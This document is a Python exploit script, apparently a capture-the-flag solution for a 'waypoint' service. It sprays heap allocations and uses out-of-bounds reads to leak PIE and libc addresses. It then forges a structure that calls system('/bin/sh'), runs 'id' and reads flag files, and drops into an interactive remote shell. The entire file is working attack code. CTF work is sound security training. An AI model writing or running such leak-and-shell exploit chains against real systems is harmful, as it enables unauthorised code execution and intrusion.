#!/usr/bin/env python3
import sys, os, struct, time, select

OFF_SYSTEM = 0x58750
OFF_WRITE = 0x11c7f0
OFF_BINSH = 0x1cc42f
OFF_CALLBACK = 0x28e0
WORKSPACE = 0xb000
TARGET = 0xc000
SZ = 0x20000
PROMPT = b"waypoint> "

def p64(x): return struct.pack("<Q", x & (2**64-1))
def u64(b): return struct.unpack("<Q", b.ljust(8, b"\0"))[0]

class Tube:
    def __init__(self, host=None, port=None):
        self.buf = b""
        self.eof = False
        if host:
            import socket
            self.sock = socket.create_connection((host, port))
            self.p = None
        else:
            import subprocess
            run = os.environ.get("RUN", "./dist/run.sh")
            self.p = subprocess.Popen([run], stdin=subprocess.PIPE,
                                      stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                      bufsize=0)
            self.sock = None

    def _fd(self):
        return self.sock.fileno() if self.sock else self.p.stdout.fileno()

    def send(self, b):
        if isinstance(b, str): b = b.encode()
        if self.sock: self.sock.sendall(b)
        else: os.write(self.p.stdin.fileno(), b)

    def _fill(self, t):
        r, _, _ = select.select([self._fd()], [], [], t)
        if not r: return False
        c = self.sock.recv(65536) if self.sock else os.read(self._fd(), 65536)
        if not c:
            self.eof = True; return False
        self.buf += c; return True

    def recvn(self, n, t=20.0):
        end = time.time() + t
        while len(self.buf) < n and not self.eof and time.time() < end:
            self._fill(0.3)
        data, self.buf = self.buf[:n], self.buf[n:]
        return data

    def recv_until(self, tok, t=20.0):
        if isinstance(tok, str): tok = tok.encode()
        end = time.time() + t
        while tok not in self.buf and not self.eof and time.time() < end:
            self._fill(0.3)
        i = self.buf.find(tok)
        if i < 0:
            data, self.buf = self.buf, b""
            return data
        i += len(tok)
        data, self.buf = self.buf[:i], self.buf[i:]
        return data


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else None
    port = int(sys.argv[2]) if len(sys.argv) > 2 else None
    DEBUG = os.environ.get("DEBUG")
    t = Tube(host, port)
    t.recv_until(PROMPT)

    def die(msg):
        sys.stderr.write("[!] " + msg + "\n"); sys.exit(1)

    LEAKN = int(os.environ.get("LEAKN", "230"))
    CHANS = int(os.environ.get("CHANS", "40"))
    every = max(2, LEAKN // CHANS)
    cmds, contacts = [], []
    for i in range(LEAKN):
        if i % every == every // 2:
            cmds.append("assign A")
        else:
            cmds.append("register 128")
            contacts.append(i)
    t.send("\n".join(cmds) + "\n")
    for _ in range(LEAKN):
        t.recv_until(PROMPT)
    if t.eof:
        die("connection closed during allocation (server time/command limit?)")
    t.send("\n".join("audit %d %d %d" % (c, -0x200, 0x200) for c in contacts) + "\n")
    pie = libc = None
    links = nonzero = 0
    saw_node = False
    consumed = 0
    for n, cid in enumerate(contacts):
        win = t.recvn(0x200)
        t.recv_until(PROMPT)
        consumed += 1
        if t.eof and len(win) < 0x200:
            die("connection closed during audit sweep (server time/command limit?)")
        if any(win): nonzero += 1
        if b"NODE" in win: saw_node = True
        if DEBUG and n < 3:
            sys.stderr.write("[dbg] contact/%d win[:16]=%s nz=%d\n"
                             % (cid, win[:16].hex(), sum(1 for x in win if x)))
        start = 0
        while True:
            j = win.find(b"LINK!!", start)
            if j < 0: break
            start = j + 1
            if j + 0x20 > len(win): continue
            links += 1
            v30 = u64(win[j + 0x10:j + 0x18])
            v38 = u64(win[j + 0x18:j + 0x20])
            if v30 & 0xfff != (OFF_CALLBACK & 0xfff): continue
            pie, libc = v30 - OFF_CALLBACK, v38 - OFF_WRITE
            break
        if pie is not None:
            break

    for _ in range(len(contacts) - consumed):
        t.recvn(0x200); t.recv_until(PROMPT)

    if pie is None:
        sys.stderr.write("[!] leak failed. diag: LINK=%d NODE=%s nonzero=%d/%d\n"
                         % (links, saw_node, nonzero, len(contacts)))
        if not saw_node:
            sys.stderr.write("    -> reads returned no data (read primitive dead / desync / EOF)\n")
        else:
            sys.stderr.write("    -> reads work but no channel in range; raise CHANS\n")
        sys.exit(1)
    sys.stderr.write("[*] pie  = %#x\n" % pie)
    sys.stderr.write("[*] libc = %#x\n" % libc)
    if pie & 0xfff or libc & 0xfff:
        die("misaligned leak, abort")

    system, binsh, tgt = libc + OFF_SYSTEM, libc + OFF_BINSH, pie + TARGET

    U = tgt + 8
    pkt = bytearray(0xf0)
    pkt[0:8] = p64(U)
    def greg(off, val): pkt[8 + off:8 + off + 8] = p64(val)
    greg(0x68, binsh)
    greg(0xa0, tgt + 0xd00)
    greg(0xa8, system)
    greg(0xe0, tgt + 0x200)

    def cmd(line):
        t.send(line + "\n"); return t.recv_until(PROMPT)
    def cmd_raw(line, raw):
        t.send(line + "\n"); t.send(raw); return t.recv_until(PROMPT)

    cmd_raw("upload %d" % len(pkt), bytes(pkt))

    nid = LEAKN
    commit_base = pie + WORKSPACE
    got = False
    for cs in [SZ + 0x1000 + d for d in (0, 0x10, -0x10, 0x20, -0x20)]:
        rid = nid; nid += 1
        cmd("reserve %d" % SZ)
        cmd_raw("calibrate %d %d %d" % (rid, -0x30, 0x10), p64(commit_base) + p64(cs))
        cmd("release %d" % rid)
        if b"aligned" in cmd("align %d" % SZ):
            sys.stderr.write("[*] aligned (commitSize=%#x) -> packet @ %#x\n" % (cs, tgt))
            got = True; break
    if not got:
        die("secondary cache align failed")

    t.send("wake\n")
    time.sleep(0.3)
    t.send("echo PWNED; id; cat flag* /flag* 2>/dev/null; echo DONE\n")
    time.sleep(0.6)
    sys.stdout.write(t.recv_until(b"DONE", 3.0).decode("latin1", "replace"))
    sys.stdout.write("\n[*] interactive (Ctrl-C to exit)\n")

    if t.buf:
        sys.stdout.write(t.buf.decode("latin1", "replace")); t.buf = b""
    fd = t._fd()
    try:
        while True:
            r, _, _ = select.select([fd, sys.stdin], [], [], 0.5)
            if fd in r:
                c = t.sock.recv(4096) if t.sock else os.read(fd, 4096)
                if not c: break
                sys.stdout.write(c.decode("latin1", "replace")); sys.stdout.flush()
            if sys.stdin in r:
                line = sys.stdin.readline()
                if not line: break
                t.send(line)
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()